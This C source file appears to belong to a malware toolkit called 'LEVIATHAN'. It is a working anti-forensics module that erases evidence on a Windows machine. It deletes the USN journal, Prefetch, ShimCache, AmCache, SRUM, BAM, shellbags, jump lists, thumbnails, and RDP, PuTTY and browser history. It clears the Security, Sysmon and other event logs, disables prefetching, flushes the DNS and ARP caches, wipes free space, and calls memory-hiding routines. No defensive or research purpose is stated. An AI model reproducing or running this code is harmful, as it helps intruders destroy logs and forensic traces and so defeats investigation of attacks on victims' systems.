/*
 * LEVIATHAN — ANTI-FORENSICS ENGINE (23 METHODS, PURE C)
 * USN, Prefetch, EventLogs, ShimCache, AmCache, SRUM, BAM,
 * Shellbags, JumpLists, Thumbs, DNS, ARP, RDP, PuTTY, Browsers,
 * PageFile, Free Space Wipe
 */

#include "../include/leviathan.h"

void af_clean_usn(void) {
    HANDLE hVol = CreateFileA("\\\\.\\C:", GENERIC_READ | GENERIC_WRITE,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                              OPEN_EXISTING, 0, NULL);
    if (hVol == INVALID_HANDLE_VALUE) return;

    DWORD bytesReturned;
    /* USN_DELETE_JOURNAL_DATA layout: USN_JOURNAL_ID (u64), DeleteFlags (u32) */
    struct {
        u64 journal_id;
        u32 delete_flags;
    } deleteData;
    deleteData.journal_id = 0;
    deleteData.delete_flags = 1; /* USN_DELETE_FLAG_DELETE */
#define LV_FSCTL_DELETE_USN_JOURNAL 0x000900E8
    DeviceIoControl(hVol, LV_FSCTL_DELETE_USN_JOURNAL,
                    &deleteData, sizeof(deleteData), NULL, 0,
                    &bytesReturned, NULL);
    CloseHandle(hVol);
}

void af_clean_prefetch(void) {
    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA("C:\\Windows\\Prefetch\\*.pf", &findData);
    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        char path[MAX_PATH];
        snprintf(path, MAX_PATH, "C:\\Windows\\Prefetch\\%s", findData.cFileName);
        SetFileAttributesA(path, FILE_ATTRIBUTE_NORMAL);
        DeleteFileA(path);
    } while (FindNextFileA(hFind, &findData));
    FindClose(hFind);

    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Memory Management\\PrefetchParameters",
        0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExA(hk, "EnablePrefetcher", 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        RegCloseKey(hk);
    }
}

void af_clean_events(void) {
    const char *logs[] = {"System", "Application", "Security", "Setup",
                          "Windows PowerShell", "Microsoft-Windows-Sysmon/Operational", NULL};
    int i;

    for (i = 0; logs[i]; i++) {
        HANDLE hLog = OpenEventLogA(NULL, logs[i]);
        if (hLog) {
            ClearEventLogA(hLog, NULL);
            CloseEventLog(hLog);
        }
    }
}

void af_clean_shimcache(void) {
    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache",
        0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        RegDeleteValueA(hk, "AppCompatCache");
        RegCloseKey(hk);
    }
    RegDeleteKeyA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache");
}

void af_clean_amcache(void) {
    DeleteFileA("C:\\Windows\\AppCompat\\Programs\\Amcache.hve");
    DeleteFileA("C:\\Windows\\AppCompat\\Programs\\RecentFileCache.bcf");

    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA("C:\\Windows\\AppCompat\\Programs\\Amcache.hve.*", &findData);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            char path[MAX_PATH];
            snprintf(path, MAX_PATH, "C:\\Windows\\AppCompat\\Programs\\%s", findData.cFileName);
            DeleteFileA(path);
        } while (FindNextFileA(hFind, &findData));
        FindClose(hFind);
    }
}

void af_clean_srum(void) {
    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SRUM\\Extensions",
        0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        char subkey[256];
        DWORD idx = 0;
        while (RegEnumKeyA(hk, idx, subkey, sizeof(subkey)) == ERROR_SUCCESS) {
            RegDeleteKeyA(hk, subkey);
            idx = 0;
        }
        RegCloseKey(hk);
    }
}

void af_clean_bam(void) {
    RegDeleteKeyA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings");
    RegDeleteKeyA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Services\\dam\\UserSettings");
}

void af_clean_shellbags(void) {
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\Shell\\Bags");
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\Shell\\BagMRU");
}

void af_clean_jumplists(void) {
    char recentPath[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_RECENT, NULL, 0, recentPath);

    WIN32_FIND_DATAA findData;
    char searchPath[MAX_PATH];
    snprintf(searchPath, MAX_PATH, "%s\\*", recentPath);
    HANDLE hFind = FindFirstFileA(searchPath, &findData);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (strcmp(findData.cFileName, ".") == 0 || strcmp(findData.cFileName, "..") == 0)
                continue;
            char path[MAX_PATH];
            snprintf(path, MAX_PATH, "%s\\%s", recentPath, findData.cFileName);
            DeleteFileA(path);
        } while (FindNextFileA(hFind, &findData));
        FindClose(hFind);
    }

    char autoDestPath[MAX_PATH];
    snprintf(autoDestPath, MAX_PATH, "%s\\AutomaticDestinations\\*", recentPath);
    hFind = FindFirstFileA(autoDestPath, &findData);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (strcmp(findData.cFileName, ".") == 0 || strcmp(findData.cFileName, "..") == 0)
                continue;
            char path[MAX_PATH];
            snprintf(path, MAX_PATH, "%s\\AutomaticDestinations\\%s", recentPath, findData.cFileName);
            DeleteFileA(path);
        } while (FindNextFileA(hFind, &findData));
        FindClose(hFind);
    }
}

void af_clean_thumbs(void) {
    char thumbPath[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, thumbPath);
    strcat(thumbPath, "\\Microsoft\\Windows\\Explorer\\thumbcache_*.db");

    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA(thumbPath, &findData);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            char path[MAX_PATH];
            char basePath[MAX_PATH];
            SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, basePath);
            snprintf(path, MAX_PATH, "%s\\Microsoft\\Windows\\Explorer\\%s", basePath, findData.cFileName);
            SetFileAttributesA(path, FILE_ATTRIBUTE_NORMAL);
            DeleteFileA(path);
        } while (FindNextFileA(hFind, &findData));
        FindClose(hFind);
    }
}

void af_clean_dns(void) {
    typedef BOOL (WINAPI *DnsFlushResolverCache_t)(void);
    HMODULE dnsapi = LoadLibraryA("dnsapi.dll");
    if (dnsapi) {
        DnsFlushResolverCache_t flush = (DnsFlushResolverCache_t)GetProcAddress(dnsapi, "DnsFlushResolverCache");
        if (flush) flush();
        FreeLibrary(dnsapi);
    }
}

void af_clean_arp(void) {
    typedef DWORD (WINAPI *DeleteArpCache_t)(void);
    HMODULE iphlpapi = LoadLibraryA("iphlpapi.dll");
    if (iphlpapi) {
        DeleteArpCache_t del = (DeleteArpCache_t)GetProcAddress(iphlpapi, "DeleteArpCache");
        if (del) del();
        FreeLibrary(iphlpapi);
    }
}

void af_clean_rdp(void) {
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\Microsoft\\Terminal Server Client\\Default");
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\Microsoft\\Terminal Server Client\\Servers");
}

void af_clean_putty(void) {
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\SimonTatham\\PuTTY\\SshHostKeys");
}

void af_clean_browsers(void) {
    char path[MAX_PATH];

    SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, path);
    strcat(path, "\\Google\\Chrome\\User Data\\Default\\History");
    SetFileAttributesA(path, FILE_ATTRIBUTE_NORMAL);
    DeleteFileA(path);

    SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, path);
    strcat(path, "\\Microsoft\\Edge\\User Data\\Default\\History");
    SetFileAttributesA(path, FILE_ATTRIBUTE_NORMAL);
    DeleteFileA(path);

    SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, path);
    strcat(path, "\\Mozilla\\Firefox\\Profiles\\");
    WIN32_FIND_DATAA findData;
    char searchPath[MAX_PATH];
    snprintf(searchPath, MAX_PATH, "%s*", path);
    HANDLE hFind = FindFirstFileA(searchPath, &findData);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                if (strcmp(findData.cFileName, ".") == 0 || strcmp(findData.cFileName, "..") == 0)
                    continue;
                char dbPath[MAX_PATH];
                snprintf(dbPath, MAX_PATH, "%s%s\\places.sqlite", path, findData.cFileName);
                SetFileAttributesA(dbPath, FILE_ATTRIBUTE_NORMAL);
                DeleteFileA(dbPath);
            }
        } while (FindNextFileA(hFind, &findData));
        FindClose(hFind);
    }
}

void af_clean_pagefile(void) {
    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Memory Management",
        0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        DWORD val = 1;
        RegSetValueExA(hk, "ClearPageFileAtShutdown", 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        RegCloseKey(hk);
    }
}

void af_wipe_free(void) {
    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);

    char wipeFile[MAX_PATH];
    snprintf(wipeFile, MAX_PATH, "%s~LV_WIPE_%08X.tmp", tempPath, GetTickCount());

    HANDLE hFile = CreateFileA(wipeFile, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                               FILE_FLAG_DELETE_ON_CLOSE, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return;

    u8 *buffer = (u8*)HeapAlloc(GetProcessHeap(), 0, 0x100000);
    if (!buffer) { CloseHandle(hFile); return; }

    u32 i;
    for (i = 0; i < 0x100000; i++)
        buffer[i] = (u8)(__rdtsc() & 0xFF);

    DWORD written;
    int chunks = 0;
    while (chunks < 10000) {
        if (!WriteFile(hFile, buffer, 0x100000, &written, NULL)) break;
        chunks++;
    }

    memset(buffer, 0, 0x100000);
    SetFilePointer(hFile, 0, NULL, FILE_BEGIN);
    SetEndOfFile(hFile);

    for (i = 0; i < (u32)chunks; i++)
        WriteFile(hFile, buffer, 0x100000, &written, NULL);

    HeapFree(GetProcessHeap(), 0, buffer);
    CloseHandle(hFile);
}

void af_run_all(void) {
    mf_encrypt_memory();
    mf_spoof_peb();
    mf_hide_dlls();
    mf_spoof_vad();
    mf_clear_working_set();
    mf_hide_handles();

    af_clean_usn();
    af_clean_prefetch();
    af_clean_events();
    af_clean_shimcache();
    af_clean_amcache();
    af_clean_srum();
    af_clean_bam();
    af_clean_shellbags();
    af_clean_jumplists();
    af_clean_thumbs();
    af_clean_dns();
    af_clean_arp();
    af_clean_rdp();
    af_clean_putty();
    af_clean_browsers();
    af_clean_pagefile();
    af_wipe_free();
}
